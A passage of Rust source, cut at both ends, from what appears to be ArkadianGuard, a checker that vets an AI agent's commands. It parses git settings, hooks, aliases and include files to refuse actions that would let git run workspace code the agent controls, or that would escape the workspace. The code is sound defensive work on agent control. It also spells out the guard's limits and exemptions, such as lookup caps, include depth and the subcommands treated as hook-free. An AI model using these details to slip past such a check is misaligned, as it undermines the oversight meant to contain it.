                        config_also_next = true;
                    } else if let Some(spec) = token.strip_prefix("-c") {
                        self.read_command_line_setting(words, spec);
                    }
                } else {
                    if token == "-c" {
                        config_next = true;
                        continue;
                    }
                    option_value_next = GIT_OPTIONS_WITH_VALUE.contains(&token.as_str());
                    before_subcommand = token.starts_with('-');
                }
                if token.starts_with("--config-env") {
                    self.unsure(format!(
                        "the setting {name} runs {shown}, which takes a git setting from an environment variable"
                    ));
                }
            }
            let script = std::mem::take(&mut script_next);
            let options_open = std::mem::take(&mut script_options);
            if script && token == "--" {
                script_next = true;
                continue;
            }
            if script && options_open {
                if script_option_value > 0 {
                    script_option_value -= 1;
                    script_next = true;
                    script_options = true;
                } else if shell_option(&token) {
                    script_next = true;
                    script_options = true;
                    script_option_value = shell_option_values(&token);
                }
            }
            if cmd && let Some(glued) = cmd_glued_script(&token) {
                if looks_like_path(glued, false) {
                    self.add_places(top, glued, &what);
                }
                self.unsure(format!("the setting {name} runs a script ({shown})"));
                self.read_script(top, &what, glued);
            }
            if cmd
                && !cmd_line_read
                && let Some(line) = &cmd_line
                && (cmd_runs_script(&token) || cmd_glued_script(&token).is_some())
            {
                cmd_line_read = true;
                let script = std::iter::once(cmd_glued_script(&token).unwrap_or_default())
                    .chain(line[at + 1..].iter().map(String::as_str))
                    .collect::<Vec<_>>()
                    .join(" ");
                self.unsure(format!("the setting {name} runs a script ({shown})"));
                self.read_script(top, &what, &script);
            }
            let bare_token = token.trim_start_matches('!');
            let powershell_script = powershell
                .then(|| powershell_script_option(bare_token))
                .flatten();
            let glued_script = powershell_script.flatten().or_else(|| {
                bare_token
                    .split_once(['=', ':'])
                    .filter(|(key, rest)| {
                        !rest.is_empty()
                            && SCRIPT_OPTIONS.contains(&key.to_ascii_lowercase().as_str())
                    })
                    .map(|(_, rest)| rest)
            });
            let script_option_word = powershell_script.is_some();
            if let Some(glued) = glued_script {
                self.unsure(format!("the setting {name} runs a script ({shown})"));
                self.read_script(top, &what, glued);
                if !script && !spaced {
                    continue;
                }
            }
            if script || spaced {
                self.home_place(top, token.trim_start_matches('!'), &what);
                if looks_like_path(&token, at == 0) {
                    self.add_places(top, token.trim_start_matches('!'), &what);
                }
                if script || !looks_like_path(&token, true) {
                    self.unsure(format!("the setting {name} runs a script ({shown})"));
                }
                let read_with_its_line = cmd_line_read
                    && base_program(&token) == "cmd"
                    && !token.contains(char::is_whitespace);
                if script && !read_with_its_line {
                    self.read_script(top, &what, &token);
                }
                continue;
            }
            let token = token.trim_start_matches('!').to_owned();
            let subcommand =
                at == 1 && takes_subcommand && !token.starts_with('-') && !token.contains('=');
            if token == "--" {
                after_dashes = !env;
                continue;
            }
            if token_base == "eval" {
                script_next = true;
            }
            if SCRIPT_OPTIONS.contains(&token.to_ascii_lowercase().as_str())
                || script_option_word
                || (shell && short_options_with_c(&token))
                || (cmd && cmd_runs_script(&token))
            {
                script_next = true;
                script_options = shell;
                continue;
            }
            let word = match token.split_once('=') {
                Some((key, rest)) if key.starts_with('-') => rest.to_owned(),
                Some((_, rest)) if !token.starts_with('-') => rest.to_owned(),
                _ if token.starts_with('-') => continue,
                _ => token,
            };
            if word.is_empty() {
                continue;
            }
            self.home_place(top, &word, &what);
            if word.starts_with('%') && word.len() == 2 {
                continue;
            }
            if word.contains('%') {
                self.unsure(format!("the setting {name} runs {shown}"));
                continue;
            }
            if looks_like_path(&word, at == 0) {
                self.add_places(top, &word, &what);
            } else if at > 0 && !after_dashes && !subcommand {
                self.bare_word(top, &word, &what, true);
            }
        }
    }
}

const MAX_INCLUDE_DEPTH: usize = 10;

const MAX_ALL_SETTING_FILES: usize = 256;

struct SettingsReader<'a> {
    root: &'a Path,
    root_key: String,
    read: usize,
    read_all: usize,
    settings: Vec<(crate::project_git::ConfigKey, bool)>,
    unread: Vec<(Vec<String>, PathBuf, bool)>,
}

fn read_at_most(file: &Path, limit: u64) -> io::Result<Option<Vec<u8>>> {
    use std::io::Read;
    let mut bytes = Vec::new();
    arkguard_winsec::open_ordinary(file)?
        .take(limit.saturating_add(1))
        .read_to_end(&mut bytes)?;
    let size = u64::try_from(bytes.len()).unwrap_or(u64::MAX);
    Ok((size <= limit).then_some(bytes))
}

impl SettingsReader<'_> {
    fn read(&mut self, file: &Path, from_repo: bool, depth: usize, code: &mut GitCode) {
        let real = code.disk.real_path(file);
        let inside = code.disk.spent || within(&self.root_key, &path_key(&real));
        if (inside && self.read >= MAX_GIT_SETTING_FILES)
            || self.read_all >= MAX_ALL_SETTING_FILES
            || depth > MAX_INCLUDE_DEPTH
        {
            code.places.push((
                self.root.to_path_buf(),
                "more git setting files than ArkadianGuard reads".to_owned(),
            ));
            return;
        }
        if depth > 0 {
            self.read_all += 1;
            if inside {
                self.read += 1;
            }
        }
        let text = match read_at_most(file, MAX_CONFIG_BYTES) {
            Ok(read) => {
                if depth == 0 {
                    self.read_all += 1;
                    if inside {
                        self.read += 1;
                    }
                }
                let Some(bytes) = read else {
                    let why = format!(
                        "the git setting file {} is larger than {MAX_CONFIG_BYTES} bytes, so it is not read",
                        file.display()
                    );
                    code.unsure(why.clone());
                    code.unchecked.get_or_insert(why);
                    return;
                };
                bytes
            }
            Err(e) if e.kind() == io::ErrorKind::NotFound => return,
            Err(e) => {
                code.unsure(format!(
                    "the git setting file {} cannot be read ({e})",
                    file.display()
                ));
                return;
            }
        };
        let keys = std::str::from_utf8(&text)
            .map_err(|e| e.to_string())
            .and_then(crate::project_git::config_keys_joined);
        let folder = file.parent().map(Path::to_path_buf).unwrap_or_default();
        let keys = match keys {
            Ok(keys) => keys,
            Err(problem) => {
                let why = format!(
                    "the git setting file {} cannot be read ({problem})",
                    file.display()
                );
                let every_place = if from_repo {
                    &mut code.too_many
                } else {
                    &mut code.bare_too_many
                };
                every_place.get_or_insert_with(|| why.clone());
                code.unsure(why);
                let pieces = value_pieces(&String::from_utf8_lossy(&text));
                self.unread.push((pieces, folder, from_repo));
                return;
            }
        };
        for k in keys {
            if matches!(k.section.as_str(), "include" | "includeif")
                && k.key == "path"
                && let Some(value) = k.value.clone()
            {
                let places = git_places(&folder, value.trim_start_matches('!'));
                let what = format!("a git setting file included by {}.path", k.section);
                self.settings.push((k, from_repo));
                for place in places {
                    code.places.push((place.clone(), what.clone()));
                    self.read(&place, from_repo, depth + 1, code);
                }
            } else {
                self.settings.push((k, from_repo));
            }
        }
    }
}

fn outside_setting_files() -> Vec<PathBuf> {
    system_setting_files(PathStyle::of_this_system())
        .iter()
        .map(PathBuf::from)
        .chain(xcode_setting_files(Path::new("/Applications")))
        .chain(outside_setting_files_from(|var| std::env::var_os(var)))
        .collect()
}

fn xcode_setting_files(applications: &Path) -> Vec<PathBuf> {
    if !cfg!(target_os = "macos") {
        return Vec::new();
    }
    let Ok(entries) = std::fs::read_dir(applications) else {
        return Vec::new();
    };
    entries
        .flatten()
        .filter(|e| {
            let name = e.file_name().to_string_lossy().into_owned();
            name.starts_with("Xcode") && name.ends_with(".app")
        })
        .map(|e| {
            e.path()
                .join("Contents/Developer/usr/share/git-core/gitconfig")
        })
        .filter(|file| file.is_file())
        .collect()
}

fn system_setting_files(paths: PathStyle) -> &'static [&'static str] {
    match paths {
        PathStyle::Windows | PathStyle::WebDemo => &[],
        PathStyle::Linux => &[
            "/etc/gitconfig",
            "/usr/etc/gitconfig",
            "/usr/local/etc/gitconfig",
            "/home/linuxbrew/.linuxbrew/etc/gitconfig",
        ],
        PathStyle::MacOs => &[
            "/Library/Developer/CommandLineTools/usr/share/git-core/gitconfig",
            "/etc/gitconfig",
            "/opt/homebrew/etc/gitconfig",
            "/opt/local/etc/gitconfig",
            "/usr/local/etc/gitconfig",
            "/usr/local/git/etc/gitconfig",
        ],
    }
}

fn outside_setting_files_from(var: impl Fn(&str) -> Option<std::ffi::OsString>) -> Vec<PathBuf> {
    let set = |name: &str| var(name).filter(|v| !v.is_empty()).map(PathBuf::from);
    let mut files = Vec::new();
    for name in ["ProgramFiles", "ProgramW6432", "ProgramFiles(x86)"] {
        if let Some(base) = set(name) {
            files.push(base.join("Git").join("etc").join("gitconfig"));
        }
    }
    if let Some(data) = set("ProgramData") {
        files.push(data.join("Git").join("config"));
    }
    files.extend(set("GIT_CONFIG_SYSTEM"));
    if let Some(global) = set("GIT_CONFIG_GLOBAL") {
        files.push(global);
    } else {
        let homes = home_folders_from(&var);
        match set("XDG_CONFIG_HOME") {
            Some(xdg) => files.push(xdg.join("git").join("config")),
            None => files.extend(
                homes
                    .iter()
                    .map(|home| home.join(".config").join("git").join("config")),
            ),
        }
        files.extend(homes.iter().map(|home| home.join(".gitconfig")));
    }
    let mut seen = Vec::new();
    files.retain(|f| {
        let key = path_key(f);
        let fresh = !seen.contains(&key);
        seen.push(key);
        fresh
    });
    files
}

#[cfg(test)]
fn git_code_with(root: &Path, outside: &[PathBuf]) -> GitCode {
    git_code_using(root, outside, DiskLookups::default())
}

fn git_code_using(root: &Path, outside: &[PathBuf], disk: DiskLookups) -> GitCode {
    let cdpath = cdpath_set_from(disk.variable);
    git_code_in(root, outside, disk, cdpath)
}

fn git_code_in(root: &Path, outside: &[PathBuf], disk: DiskLookups, cdpath: bool) -> GitCode {
    let mut code = GitCode {
        disk,
        cdpath,
        ..GitCode::default()
    };
    let Some((git_dir, folder)) = discovered_git_dir(root) else {
        return code;
    };
    for dir in [root.join(".git"), folder.join(".git"), git_dir.clone()] {
        if !code.git_dirs.contains(&dir) {
            code.git_dirs.push(dir);
        }
    }
    let common = match crate::paths::read_ordinary_text(&git_dir.join("commondir")) {
        Ok(text) if !text.trim().is_empty() => git_dir.join(text.trim()),
        _ => git_dir.clone(),
    };
    code.places
        .push((git_dir.clone(), "git's folder".to_owned()));
    code.places
        .push((common.clone(), "git's common folder (commondir)".to_owned()));
    let root_key = path_key(&code.disk.real_path_always(root));
    let mut reader = SettingsReader {
        root,
        root_key: root_key.clone(),
        read: 0,
        read_all: 0,
        settings: Vec::new(),
        unread: Vec::new(),
    };
    for file in outside {
        reader.read(file, false, 0, &mut code);
    }
    reader.read(&common.join("config"), true, 0, &mut code);
    reader.read(&git_dir.join("config.worktree"), true, 0, &mut code);
    let settings = reader.settings;
    let unread = reader.unread;
    let value_of = |name: &str| {
        settings
            .iter()
            .rev()
            .find(|(k, _)| format!("{}.{}", k.section, k.key) == name)
            .and_then(|(k, _)| k.value.clone())
    };
    let top = match value_of("core.worktree") {
        Some(worktree) => setting_place(&git_dir, &worktree),
        None => folder,
    };
    let hooks_folders = match value_of("core.hookspath") {
        Some(path) => git_places(&top, path.trim_start_matches('!')),
        None => vec![common.join("hooks")],
    };
    for hooks in &hooks_folders {
        code.places
            .push((hooks.clone(), "git's hooks folder".to_owned()));
    }
    code.hooks = hooks_folders.into_iter().next();
    for (pieces, base, from_repo) in unread {
        let what = "a file named in a git setting file that cannot be read";
        for (count, piece) in pieces
            .iter()
            .filter(|p| !names_the_top(p) && looks_like_path(p, false))
            .enumerate()
        {
            if count >= MAX_SETTING_PLACES {
                let slot = if from_repo {
                    &mut code.too_many
                } else {
                    &mut code.bare_too_many
                };
                slot.get_or_insert_with(|| {
                    format!("{what}, which names more than {MAX_SETTING_PLACES} files")
                });
                break;
            }
            for place in expanded_places(&top, piece, true)
                .into_iter()
                .chain(expanded_places(&base, piece, true))
            {
                let found = (place, what.to_owned());
                if from_repo {
                    code.places.push(found);
                } else {
                    code.bare_places.push(found);
                }
            }
        }
    }
    let aliases: Vec<String> = settings
        .iter()
        .filter(|(k, _)| k.section == "alias" && !k.key.is_empty())
        .map(|(k, _)| k.key.to_ascii_lowercase())
        .collect();
    for (k, from_repo) in &settings {
        let name = format!("{}.{}", k.section, k.key);
        if matches!(k.section.as_str(), "browser" | "man")
            || matches!(name.as_str(), "web.browser" | "help.browser")
        {
            code.help_runs = true;
        }
        let Some(value) = k.value.as_deref() else {
            continue;
        };
        if !crate::project_git::runs_programs(k)
            || matches!(k.section.as_str(), "include" | "includeif")
            || matches!(
                name.as_str(),
                "core.worktree" | "core.excludesfile" | "core.attributesfile" | "core.hookspath"
            )
        {
            continue;
        }
        let setting = SettingValue {
            command: names_a_command(k, value),
            no_shell: no_shell_setting(k),
            used: setting_use(&name, &k.section),
            name,
            value,
            depth: 0,
        };
        code.read_setting(&setting, &top, &root_key, *from_repo, &aliases);
    }
    code
}

fn active_hooks(hooks: &Path) -> Vec<String> {
    let Ok(entries) = std::fs::read_dir(hooks) else {
        return Vec::new();
    };
    entries
        .flatten()
        .filter_map(|entry| {
            let name = entry.file_name().to_string_lossy().into_owned();
            let is_file = entry.file_type().is_ok_and(|t| !t.is_dir());
            (is_file && !name.to_ascii_lowercase().ends_with(".sample")).then_some(name)
        })
        .collect()
}

const INDEX_HOOK_GIT: &[&str] = &["diff", "describe"];

const HOOK_FREE_GIT: &[&str] = &[
    "log",
    "show",
    "diff",
    "grep",
    "ls-files",
    "ls-tree",
    "rev-parse",
    "rev-list",
    "cat-file",
    "blame",
    "annotate",
    "describe",
    "show-ref",
    "for-each-ref",
    "shortlog",
    "name-rev",
    "merge-base",
    "var",
    "version",
    "help",
    "count-objects",
    "check-ignore",
    "check-attr",
    "whatchanged",
    "diff-tree",
    "diff-index",
    "diff-files",
    "range-diff",
    "format-patch",
    "archive",
    "cherry",
    "show-branch",
    "verify-commit",
    "verify-tag",
    "ls-remote",
    "config",
];

fn git_code_issue(
    rules: &RuleSet,
    ws: &Workspace,
    layers: &[&UserRules],
    (action, target): (&str, &str),
    words: &[(String, String)],
) -> Option<String> {
    git_code_issue_in(
        rules,
        ws,
        layers,
        (action, target),
        words,
        DiskLookups::default(),
    )
}

#[cfg(test)]
fn git_code_issue_using(
    rules: &RuleSet,
    ws: &Workspace,
    layers: &[&UserRules],
    (action, target): (&str, &str),
    disk: DiskLookups,
) -> Option<String> {
    git_code_issue_in(
        rules,
        ws,
        layers,
        (action, target),
        &whole_words(action),
        disk,
    )
}

fn git_code_issue_in(
    rules: &RuleSet,
    ws: &Workspace,
    layers: &[&UserRules],
    (action, target): (&str, &str),
    words: &[(String, String)],
    disk: DiskLookups,
) -> Option<String> {
    let root = native_of(ws, &ws.root).unwrap_or_else(|| PathBuf::from(&ws.root));
    let mut code = git_code_using(&root, &outside_setting_files(), disk);
    let root_key = path_key(&code.disk.real_path_always(&root));
    let dot_git = format!("{root_key}/.git");
    let named = std::iter::once(target.to_owned())
        .chain(words.iter().map(|(_, w)| w.clone()))
        .chain(
            std::iter::once_with(|| argument_files(action, ws.paths))
                .flat_map(|files| files.into_iter().map(|(w, _)| w)),
        );
    let place_of = |word: &str, disk: &mut DiskLookups| {
        let c = canonicalize(word, ws);
        if c.is_url {
            return None;
        }
        native_of(ws, &c.path).map(|n| path_key(&disk.real_path(&n)))
    };
    let lookups_spent = |word: &str| {
        format!(
            "{} cannot be looked up on disk: the command and the git settings name more paths than ArkadianGuard looks up ({MAX_DISK_LOOKUPS})",
            word.chars().take(120).collect::<String>()
        )
    };
    let mut root_is_git_dir = false;
    let stricter = crate::agent_rules::has_stricter_rule(layers);
    let repo_places = std::mem::take(&mut code.places);
    let bare_places = if stricter {
        std::mem::take(&mut code.bare_places)
    } else {
        Vec::new()
    };
    let too_many = code
        .too_many
        .clone()
        .or(code.bare_too_many.clone().filter(|_| stricter));
    let mut listed = std::collections::HashSet::new();
    let places: Vec<(String, String)> = repo_places
        .into_iter()
        .chain(bare_places)
        .filter(|(p, _)| listed.insert(p.clone()))
        .map(|(p, what)| (path_key(&code.disk.real_path(&p)), what))
        .filter(|(p, _)| {
            root_is_git_dir |= *p == root_key;
            within(&root_key, p) && !within(&dot_git, p) && *p != root_key
        })
        .collect();
    let overflow: Vec<(String, String)> = if stricter {
        std::mem::take(&mut code.bare_overflow)
            .into_iter()
            .map(|(top, why)| (path_key(&code.disk.real_path_always(&top)), why))
            .collect()
    } else {
        Vec::new()
    };
    root_is_git_dir |= root_key
        .rsplit_once('/')
        .is_some_and(|(parent, _)| overflow.iter().any(|(top, _)| top == parent));
    let mut place_at: std::collections::HashMap<&str, usize> = std::collections::HashMap::new();
    let mut place_lengths = std::collections::HashSet::new();
    for (at, (place, _)) in places.iter().enumerate() {
        place_at.entry(place.as_str()).or_insert(at);
        place_lengths.insert(place.len());
    }
    let holding = |place: &str| {
        place
            .bytes()
            .enumerate()
            .filter(|(_, b)| *b == b'/')
            .map(|(end, _)| end)
            .chain(std::iter::once(place.len()))
            .filter(|end| place_lengths.contains(end))
            .filter_map(|end| place_at.get(&place[..end]).copied())
            .chain(
                tagged_python_place(place)
                    .and_then(|tagged| place_at.get(tagged.as_str()).copied()),
            )
            .min()
            .map(|at| &places[at].1)
    };
    let unchecked = code.unchecked.clone().or_else(|| {
        code.disk.spent.then(|| {
            format!("git settings name more files than ArkadianGuard looks up on disk ({MAX_DISK_LOOKUPS})")
        })
    });
    if let Some(why) = &unchecked {
        code.unsure(why.clone());
    }
    for word in named {
        let Some(place) = place_of(&word, &mut code.disk) else {
            continue;
        };
        if code.disk.spent {
            return Some(lookups_spent(&word));
        }
        if within(&dot_git, &place) {
            return Some(format!(
                "{} leads into .git on disk",
                word.chars().take(120).collect::<String>()
            ));
        }
        let in_overflow = overflow
            .iter()
            .find(|(top, _)| within(top, &place))
            .map(|(_, why)| why);
        if let Some(what) = holding(&place).or(in_overflow) {
            return Some(format!(
                "{} is inside {what}, which is in the workspace — git runs code from there",
                word.chars().take(120).collect::<String>()
            ));
        }
        if let Some(why) = &unchecked
            && within(&root_key, &place)
        {
            return Some(format!(
                "{} is in the workspace, and git may run any file in it ({why})",
                word.chars().take(120).collect::<String>()
            ));
        }
        if let Some(what) = &too_many
            && within(&root_key, &place)
        {
            return Some(format!(
                "{} is in the workspace, and git runs {what} — too many to check one by one",
                word.chars().take(120).collect::<String>()
            ));
        }
    }
    let root_place = (
        root_key.clone(),
        "git's folder (the workspace root itself)".to_owned(),
    );
    let every_place = unchecked.or(too_many).map(|what| (root_key.clone(), what));
    let risky = places
        .first()
        .or(every_place.as_ref())
        .or_else(|| root_is_git_dir.then_some(&root_place));
    let git_usage = std::cell::OnceCell::new();
    let usage_of = || git_usage.get_or_init(|| crate::agent_rules::git_use(action));
    if let Some((place, what)) = risky {
        let usage = usage_of();
        if let Some(writer) = &usage.writes_tree {
            return Some(format!(
                "{writer} writes the working tree while {what} is inside it ({place})"
            ));
        }
        if usage.runs_git && stricter {
            return Some(format!(
                "git runs code from {what}, which is inside the workspace ({place})"
            ));
        }
    }
    if stricter {
        let usage = usage_of();
        let hooks = code.hooks.as_deref().map(active_hooks).unwrap_or_default();
        let index_hook = hooks.iter().any(|h| {
            h.eq_ignore_ascii_case("post-index-change")
                || h.eq_ignore_ascii_case("post-index-change.exe")
        });
        let fires = usage.subcommands.iter().find(|sub| {
            !HOOK_FREE_GIT.contains(&sub.as_str())
                || (index_hook && INDEX_HOOK_GIT.contains(&sub.as_str()))
        });
        if let (Some(sub), Some(hook)) = (fires, hooks.first()) {
            return Some(format!(
                "git {sub} can run the hook {hook}, which may run files the agent can change"
            ));
        }
        let uses_settings = usage
            .subcommands
            .iter()
            .find(|sub| sub.as_str() != "version" && (sub.as_str() != "help" || code.help_runs));
        let judged = uses_settings
            .zip(code.unsure.as_deref())
            .or_else(|| usage.may_edit.as_ref().zip(code.editor_unsure.as_deref()))
            .or_else(|| usage.opens_pager.as_ref().zip(code.pager_unsure.as_deref()));
        if let Some((sub, unsure)) = judged {
            return Some(format!(
                "git {sub} can use a setting that runs a program ({unsure}), which cannot be shown to stay outside the workspace"
            ));
        }
    }
    let has_dot_git = std::fs::symlink_metadata(root.join(".git")).is_ok();
    if has_dot_git {
        return None;
    }
    let file_tool = rules
        .commands
        .tools
        .iter()
        .any(|t| t.eq_ignore_ascii_case(action.trim()));
    let writes = if file_tool {
        !matches!(
            action.trim().to_ascii_lowercase().as_str(),
            "read_file" | "grep" | "list_dir"
        )
    } else {
        false
    };
    let written: Vec<String> = if writes {
        vec![target.to_owned()]
    } else {
        crate::agent_policy::argument_words(action)
            .into_iter()
            .filter(|(program, _)| {
                FILE_WRITERS.contains(&crate::agent_policy::program_name(program).as_str())
            })
            .map(|(_, w)| w)
            .collect()
    };
    for word in written {
        let Some(place) = place_of(&word, &mut code.disk) else {
            continue;
        };
        if code.disk.spent {
            return Some(lookups_spent(&word));
        }
        let Some(rel) = place.strip_prefix(&format!("{root_key}/")) else {
            continue;
        };
        let parts: Vec<String> = rel.split('/').map(plain_name).collect();
        let first = parts.first().map(String::as_str).unwrap_or_default();
        let whole = parts.len() == 1;
        let named = (whole && ROOT_GIT_NAMES.contains(&first))
            || ROOT_GIT_FOLDERS.contains(&first)
            || (root_is_git_dir
                && ((whole && ROOT_GIT_DIR_NAMES.contains(&first))
                    || ROOT_GIT_DIR_FOLDERS.contains(&first)));
        if named {
            return Some(format!(
                "{} would make the workspace root look like git's own folder (the root has no .git)",
                word.chars().take(120).collect::<String>()
            ));
        }
    }
    None
}

fn repository_above(root: &Path) -> Option<PathBuf> {
    if is_repository(root) {
        return None;
    }
    root.ancestors()
        .skip(1)
        .find(|folder| folder.join(".git").exists())
        .map(Path::to_path_buf)
}

fn is_repository(folder: &Path) -> bool {
    let git = folder.join(".git");
    if git.is_file() {
        return crate::paths::read_ordinary_text(&git)
            .is_ok_and(|t| t.trim_start_matches('\u{feff}').starts_with("gitdir:"));
    }
    git.join("HEAD").is_file() && git.join("objects").is_dir() && git.join("refs").is_dir()
}

enum Walk {
    Clean,
    Found(String),
    Again,
}

fn link_below(root: &Path, folder: &Path, ignored: &Ignored, skip: bool, seen: &mut usize) -> Walk {
    let mut stack = vec![folder.to_path_buf()];
    while let Some(dir) = stack.pop() {
        let entries = match std::fs::read_dir(&dir) {
            Ok(entries) => entries,
            Err(e) => {
                return Walk::Found(format!(
                    "a folder that could not be listed ({}: {e})",
                    dir.display()
                ));
            }
        };
        let at_root = dir.as_path() == root;
        for entry in entries {
            *seen += 1;
            if *seen > MAX_ADD_WALK {
                return Walk::Found(format!(
                    "more than {MAX_ADD_WALK} files and folders — too many to check for links"
                ));
            }
            let entry = match entry {
                Ok(entry) => entry,
                Err(e) => return Walk::Found(format!("a folder that could not be listed ({e})")),
            };
            let path = entry.path();
            let meta = match std::fs::symlink_metadata(&path) {
                Ok(meta) => meta,
                Err(e) => {
                    return Walk::Found(format!("{} could not be checked ({e})", path.display()));
                }
            };
            if let Some(kind) = special_entry(&meta) {
                return Walk::Found(format!("{} ({kind:?})", path.display()));
            }
            let name = entry.file_name().to_string_lossy().to_ascii_lowercase();
            if !meta.is_dir() {
                if skip && !at_root && name == ".gitignore" && has_negation(&path) {
                    return Walk::Again;
                }
                continue;
            }
            if name == ".git" || (skip && ignored.skips(&name, at_root)) {
                continue;
            }
            stack.push(path);
        }
    }
    Walk::Clean
}

fn has_negation(path: &Path) -> bool {
    crate::paths::read_ordinary(path).map_or(true, |bytes| bytes.contains(&b'!'))
}

struct Ignored {
    anywhere: Vec<String>,
    at_root: Vec<String>,
}

impl Ignored {
    fn read(root: &Path) -> Self {
        let none = Self {
            anywhere: Vec::new(),
            at_root: Vec::new(),
        };
        let file = root.join(".gitignore");
        match std::fs::symlink_metadata(&file) {
            Ok(meta) if special_entry(&meta).is_none() && meta.is_file() => {}
            _ => return none,
        }
        let Ok(text) = crate::paths::read_ordinary_text(&file) else {
            return none;
        };
        let text = text.strip_prefix('\u{feff}').unwrap_or(&text);
        let mut lines = Vec::new();
        for raw in text.split('\n') {
            let line = raw.strip_suffix('\r').unwrap_or(raw).trim_end_matches(' ');
            if line.is_empty() || line.starts_with('#') {
                continue;
            }
            lines.push(line);
        }
        fn plain(line: &str) -> Option<(bool, String)> {
            if line.contains(|c: char| c.is_whitespace() || "\\*?[".contains(c)) {
                return None;
            }
            let anchored = line.starts_with('/');
            let mut body = line.trim_start_matches('/');
            let mut deep = false;
            while let Some(rest) = body.strip_prefix("**/") {
                body = rest;
                deep = true;
            }
            let (body, tied) = match body.strip_suffix("/**") {
                Some(rest) => (rest, true),
                None => (body, false),
            };
            let name = body.strip_suffix('/').unwrap_or(body);
            if name.is_empty() || name.contains('/') || name == "." || name == ".." {
                return None;
            }
            let anywhere = deep || (!anchored && !tied);
            Some((anywhere, name.to_ascii_lowercase()))
        }
        let mut brought_back = Vec::new();
        for line in lines.iter().filter_map(|l| l.strip_prefix('!')) {
            match plain(line) {
                Some((_, name)) => brought_back.push(name),
                None => return none,
            }
        }
        let (mut anywhere, mut at_root) = (Vec::new(), Vec::new());
        for line in lines.iter().filter(|l| !l.starts_with('!')) {
            let Some((any, name)) = plain(line) else {
                continue;
            };
            if brought_back.contains(&name) {
                continue;
            }
            if any {
                anywhere.push(name)
            } else {
                at_root.push(name)
            }
        }
        Self { anywhere, at_root }
    }

    fn skips(&self, name: &str, at_root: bool) -> bool {
        self.anywhere.iter().any(|n| n == name)
            || (at_root && self.at_root.iter().any(|n| n == name))
    }
}

fn bash_word_places(word: &str) -> Vec<String> {
    let b = word.as_bytes();
    let digit = usize::from(
        b.first().is_some_and(u8::is_ascii_digit) && matches!(b.get(1), Some(b'<' | b'>')),
    );
    let arrows = b[digit..]
        .iter()
        .take_while(|c| matches!(c, b'<' | b'>'))
        .count();
    let word = if arrows > 0 {
        &word[digit + arrows..]
    } else {
        word
    };
    let mut out = vec![word.to_owned()];
    if word.starts_with('-') {
        for sep in ['=', ':'] {
            if let Some((_, value)) = word.split_once(sep)
                && !value.is_empty()
                && !out.iter().any(|o| o == value)
            {
                out.push(value.to_owned());
            }
        }
    }
    out
}

fn on_workspace_drive(text: &str, ws: &Workspace) -> bool {
    let root = ws.root.as_bytes();
    let b = text.as_bytes();
    root.len() >= 3 && root[2] == b':' && !b.is_empty() && root[1].eq_ignore_ascii_case(&b[0])
}

fn folder_readings(folders: Vec<String>) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    for folder in folders {
        let readings = other_readings(&folder).into_iter().map(|(_, t)| t);
        for text in std::iter::once(folder.clone()).chain(readings) {
            if !out.contains(&text) {
                out.push(text);
            }
        }
    }
    out
}

fn drive_relative(tail: &str) -> Option<String> {
    let b = tail.as_bytes();
    let relative = b.len() >= 2
        && b[0].is_ascii_alphabetic()
        && b[1] == b':'
        && !matches!(b.get(2), Some(b'\\' | b'/'));
    (relative && Path::new(&format!("{}:\\", &tail[..1])).exists()).then(|| {
        format!(
            "{tail} can be a path on the drive {}: outside the workspace",
            tail[..1].to_ascii_uppercase()
        )
    })
}

fn is_relative(text: &str) -> bool {
    let b = text.as_bytes();
    !text.starts_with(['/', '\\', '~'])
        && !(b.len() >= 2 && b[0].is_ascii_alphabetic() && b[1] == b':')
}

fn word_on_disk(
    rules: &RuleSet,
    ws: &Workspace,
    layers: &[&UserRules],
    word: &str,
    folders: &[String],
    seen: &mut Seen,
) -> Option<String> {
    let readings = std::iter::once((None, word.to_owned()))
        .chain(other_readings(word).into_iter().map(|(s, t)| (Some(s), t)));
    for (shell, mut text) in readings {
        let what = match shell {
            None => format!("the argument {word}"),
            Some(shell) => format!("the argument {word} (as {shell} reads it: {text})"),
        };
        if let Some(why) = drive_relative(&text) {
            if !on_workspace_drive(&text, ws) {
                return Some(format!("{what}: {why}"));
            }
            text = text[2..].to_owned();
            let c = canonicalize(&text, ws);
            if !std::iter::once(&c.path)
                .chain(c.as_written.as_ref())
                .all(|p| ws.contains(p))
            {
                return Some(format!(
                    "{what}: read from the workspace, {} is outside it",
                    c.path
                ));
            }
        }
        let joins: &[String] = if is_relative(&text) { folders } else { &[] };
        let joined = joins.iter().map(|f| format!("{f}/{text}"));
        for whole in std::iter::once(text.clone()).chain(joined) {
            let file = before_stream(&whole).map(str::to_owned);
            for place in std::iter::once(whole).chain(file) {
                if let Some(why) = place_on_disk(rules, ws, layers, &place, &what, seen) {
                    return Some(why);
                }
            }
        }
    }
    None
}

fn place_on_disk(
    rules: &RuleSet,
    ws: &Workspace,
    layers: &[&UserRules],
    place: &str,
    what: &str,
    seen: &mut Seen,
) -> Option<String> {
    seen.places += 1;
    seen.bytes += place.len();
    if seen.places > MAX_DISK_PLACES || seen.bytes > MAX_DISK_BYTES {
        return Some(format!(
            "the command names more places than can be looked at on disk ({MAX_DISK_PLACES} places or {MAX_DISK_BYTES} bytes)"
        ));
    }
    if home_the_shell_uses_differs(ws, place) {
        return Some(format!("{what} {OTHER_HOME}"));
    }
    if let Some(why) = climbs_out_of_link(ws, place, seen) {
        return Some(format!("{what} {why}"));
    }
    let c = canonicalize(place, ws);
    let keeps_a_space = c.ambiguous == Some(SPACE_IN_NAME);
    let can_be_a_name = if ws.paths.is_unix() {
        c.is_url || c.ambiguous.is_some() || is_file_address(place)
    } else {
        keeps_a_space
    };
    if can_be_a_name && let Some(issue) = exact_on_disk(ws, place, seen) {
        let why = c.ambiguous.unwrap_or("an address that can be a name");
        return Some(format!("{what} is an ambiguous path ({why}) and {issue}"));
    }
    if ws.paths.is_unix()
        && let (true, Some(local)) = (c.is_url, &c.local)
    {
        return disk_issue(rules, ws, layers, local, what, seen);
    }
    let read_on = keeps_a_space || c.ambiguous == Some(SHORT_NAME);
    if c.is_url || (c.ambiguous.is_some() && !read_on) {
        return None;
    }
    let mut in_project = false;
    for path in std::iter::once(&c.path).chain(c.as_written.as_ref()) {
        if !ws.contains(path) {
            continue;
        }
        in_project = true;
        if let Some(why) = disk_issue(rules, ws, layers, path, what, seen) {
            return Some(why);
        }
    }
    let why = in_project.then(|| kept_end_on_disk(ws, place, seen))??;
    Some(format!("{what} {why}"))
}

const OTHER_HOME: &str = "starts with ~, and HOME names another folder than the user folder of this system, so where it leads is not certain";

fn is_file_address(text: &str) -> bool {
    text.trim()
        .get(..5)
